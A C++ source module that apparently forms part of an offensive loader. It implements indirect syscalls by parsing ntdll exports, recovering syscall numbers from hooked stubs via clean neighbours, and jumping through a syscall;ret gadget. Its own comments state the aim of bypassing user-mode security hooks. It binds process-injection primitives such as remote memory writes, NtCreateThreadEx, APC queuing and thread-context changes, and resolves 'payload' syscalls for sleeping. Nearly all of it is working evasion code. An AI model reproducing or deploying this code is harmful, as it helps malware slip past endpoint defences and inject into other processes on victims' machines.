#include "syscalls.h"
#include <cstdio>
#include <cstring>
#include <vector>
#include <algorithm>
#include <type_traits>

namespace sc {

Sys sys;

namespace {

struct ExportTable {
    uint8_t* base = nullptr;
    IMAGE_EXPORT_DIRECTORY* dir = nullptr;
    uint32_t dirRva = 0;
    uint32_t dirSize = 0;
    DWORD* names = nullptr;
    WORD* ordinals = nullptr;
    DWORD* functions = nullptr;
    DWORD count = 0;
};

bool get_export_table(ExportTable& t) {
    if (!t.base) return false;
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(t.base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(t.base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    auto& dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dd.VirtualAddress || !dd.Size) return false;
    t.dirRva = dd.VirtualAddress;
    t.dirSize = dd.Size;
    t.dir = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(t.base + dd.VirtualAddress);
    t.names = reinterpret_cast<DWORD*>(t.base + t.dir->AddressOfNames);
    t.ordinals = reinterpret_cast<WORD*>(t.base + t.dir->AddressOfNameOrdinals);
    t.functions = reinterpret_cast<DWORD*>(t.base + t.dir->AddressOfFunctions);
    t.count = t.dir->NumberOfNames;
    return true;
}

bool inspect_stub(uint8_t* p, uint32_t& outSsn, uint8_t** outGadget) {
    // Modern Windows 10/11 NTDLL layout:
    //   4C 8B D1             mov r10,rcx
    //   B8 xx xx xx xx       mov eax,<ssn>
    //   F6 04 25 ... 01      test byte ptr [SharedUserData+...],1
    //   75 03                jne native_syscall
    //   0F 05                syscall
    //   C3                   ret
    //   8B D1 ...            (later builds may vary slightly)
    if (!(p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8))
        return false;
    uint32_t ssn = *reinterpret_cast<uint32_t*>(p + 4);
    for (int i = 8; i < 40; ++i) {
        if (p[i] == 0x0F && p[i + 1] == 0x05) {
            outSsn = ssn;
            if (outGadget) *outGadget = p + i;
            return true;
        }
    }
    return false;
}

bool find_named_export(const ExportTable& t, const char* name, uint32_t* outRva) {
    for (DWORD i = 0; i < t.count; ++i) {
        const char* n = reinterpret_cast<const char*>(t.base + t.names[i]);
        if (std::strcmp(n, name) == 0) {
            WORD ord = t.ordinals[i];
            DWORD rva = t.functions[ord];
            // Skip forwards (Nt* exports are never forwarded on Windows).
            if (rva >= t.dirRva && rva < t.dirRva + t.dirSize)
                return false;
            if (outRva) *outRva = rva;
            return true;
        }
    }
    return false;
}

} // namespace

uint32_t Sys::Ssn(const char* name, uint8_t** outGadget) {
    uint8_t* base = ntdll ? ntdll : reinterpret_cast<uint8_t*>(GetModuleHandleA("ntdll.dll"));
    if (!base) return 0;
    ExportTable t;
    t.base = base;
    if (!get_export_table(t)) return 0;
    uint32_t rva = 0;
    if (!find_named_export(t, name, &rva)) return 0;
    return ssn_from_rva(rva, outGadget);
}

uint32_t Sys::ssn_from_rva(uint32_t targetRva, uint8_t** outGadget) {
    if (!ntdll) return 0;
    uint32_t ssn = 0;
    uint8_t* g = nullptr;
    if (inspect_stub(ntdll + targetRva, ssn, &g)) {
        if (outGadget) *outGadget = g;
        if (!gadget) gadget = g;
        return ssn;
    }

    // Hooked stub: infer the SSN from the nearest clean Nt*/Zw* neighbour.
    // On Windows x64 all NTDLL syscall stubs are 0x20-byte aligned and
    // ordered by SSN, so this recovers the original service number.
    ExportTable t;
    t.base = ntdll;
    if (!get_export_table(t)) return 0;
    int64_t bestDiff = INT64_MAX;
    uint32_t bestSsn = 0;
    for (DWORD i = 0; i < t.count; ++i) {
        const char* n = reinterpret_cast<const char*>(ntdll + t.names[i]);
        if (!((n[0] == 'N' && n[1] == 't') || (n[0] == 'Z' && n[1] == 'w')))
            continue;
        DWORD rva = t.functions[t.ordinals[i]];
        if (rva >= t.dirRva && rva < t.dirRva + t.dirSize)
            continue;
        if (rva == targetRva)
            continue;
        uint32_t candSsn = 0;
        uint8_t* candG = nullptr;
        if (!inspect_stub(ntdll + rva, candSsn, &candG))
            continue;
        if (!gadget && candG) gadget = candG;
        int64_t diff = static_cast<int64_t>(targetRva) - static_cast<int64_t>(rva);
        if (diff % 0x20 != 0)
            continue;
        int64_t inferred = static_cast<int64_t>(candSsn) + diff / 0x20;
        if (inferred < 0 || inferred > 0x4000)
            continue;
        int64_t ad = diff < 0 ? -diff : diff;
        if (ad < bestDiff) {
            bestDiff = ad;
            bestSsn = static_cast<uint32_t>(inferred);
        }
    }
    if (bestDiff != INT64_MAX) {
        if (outGadget) *outGadget = gadget;
        return bestSsn;
    }
    return 0;
}

void* Sys::Stub(const char* name, uint32_t* outSsn) {
    if (!stubMem || stubNext + 0x20 > 0xF00) return nullptr;
    uint32_t ssn = Ssn(name);
    if (!ssn) return nullptr;
    if (!gadget) return nullptr;
    uint8_t* s = stubMem + stubNext;
    stubNext += 0x20;
    // mov r10, rcx
    s[0] = 0x4C; s[1] = 0x8B; s[2] = 0xD1;
    // mov eax, ssn
    s[3] = 0xB8;
    *reinterpret_cast<uint32_t*>(s + 4) = ssn;
    // jmp qword ptr [rip+0]
    s[8] = 0xFF; s[9] = 0x25;
    *reinterpret_cast<uint32_t*>(s + 10) = 0;
    *reinterpret_cast<uint64_t*>(s + 14) = reinterpret_cast<uint64_t>(gadget);
    if (outSsn) *outSsn = ssn;
    return s;
}

bool Sys::Init() {
    if (ready) return true;
    ntdll = reinterpret_cast<uint8_t*>(GetModuleHandleA("ntdll.dll"));
    if (!ntdll) return false;

    // Find a clean syscall;ret gadget in the live ntdll first.
    ExportTable t;
    t.base = ntdll;
    if (!get_export_table(t)) return false;
    for (DWORD i = 0; i < t.count && !gadget; ++i) {
        const char* n = reinterpret_cast<const char*>(ntdll + t.names[i]);
        if (!((n[0] == 'N' && n[1] == 't') || (n[0] == 'Z' && n[1] == 'w')))
            continue;
        DWORD rva = t.functions[t.ordinals[i]];
        if (rva >= t.dirRva && rva < t.dirRva + t.dirSize) continue;
        uint32_t dummy = 0;
        uint8_t* g = nullptr;
        if (inspect_stub(ntdll + rva, dummy, &g)) gadget = g;
    }

    stubMem = reinterpret_cast<uint8_t*>(
        VirtualAlloc(nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!stubMem) return false;

    if (!gadget) {
        // All NTDLL stubs appear hooked; fall back to an owned syscall;ret.
        // This still bypasses user-mode hooks, but has no NTDLL origin.
        uint8_t* g = stubMem + 0xF00;
        g[0] = 0x0F; g[1] = 0x05; g[2] = 0xC3;
        gadget = g;
    }

    auto bind = [&](const char* name, auto& fn, uint32_t* ssn = nullptr) -> bool {
        void* p = Stub(name, ssn);
        if (!p) {
            std::fprintf(stderr, "[syscalls] unresolved %s\n", name);
            return false;
        }
        fn = reinterpret_cast<std::decay_t<decltype(fn)>>(p);
        return true;
    };

    bool ok = true;
    ok &= bind("NtClose", NtClose, &SsnNtClose);
    ok &= bind("NtQueryInformationProcess", NtQueryInformationProcess);
    ok &= bind("NtReadVirtualMemory", NtReadVirtualMemory);
    ok &= bind("NtWriteVirtualMemory", NtWriteVirtualMemory);
    ok &= bind("NtProtectVirtualMemory", NtProtectVirtualMemory);
    ok &= bind("NtAllocateVirtualMemory", NtAllocateVirtualMemory);
    ok &= bind("NtFreeVirtualMemory", NtFreeVirtualMemory);
    ok &= bind("NtCreateSection", NtCreateSection);
    ok &= bind("NtMapViewOfSection", NtMapViewOfSection);
    ok &= bind("NtUnmapViewOfSection", NtUnmapViewOfSection);
    ok &= bind("NtSuspendThread", NtSuspendThread);
    ok &= bind("NtResumeThread", NtResumeThread);
    ok &= bind("NtGetContextThread", NtGetContextThread);
    ok &= bind("NtSetContextThread", NtSetContextThread);
    ok &= bind("NtCreateThreadEx", NtCreateThreadEx, &SsnNtCreateThreadEx);
    ok &= bind("NtQueueApcThread", NtQueueApcThread);
    ok &= bind("NtFlushInstructionCache", NtFlushInstructionCache);
    if (!ok) return false;

    SsnNtContinue = Ssn("NtContinue");
    SsnNtDelayExecution = Ssn("NtDelayExecution");
    if (!SsnNtContinue || !SsnNtDelayExecution) {
        std::fprintf(stderr, "[syscalls] could not resolve payload syscall numbers\n");
        return false;
    }

    DWORD old = 0;
    if (!VirtualProtect(stubMem, 0x1000, PAGE_EXECUTE_READ, &old)) return false;
    ready = true;
    return true;
}

} // namespace sc
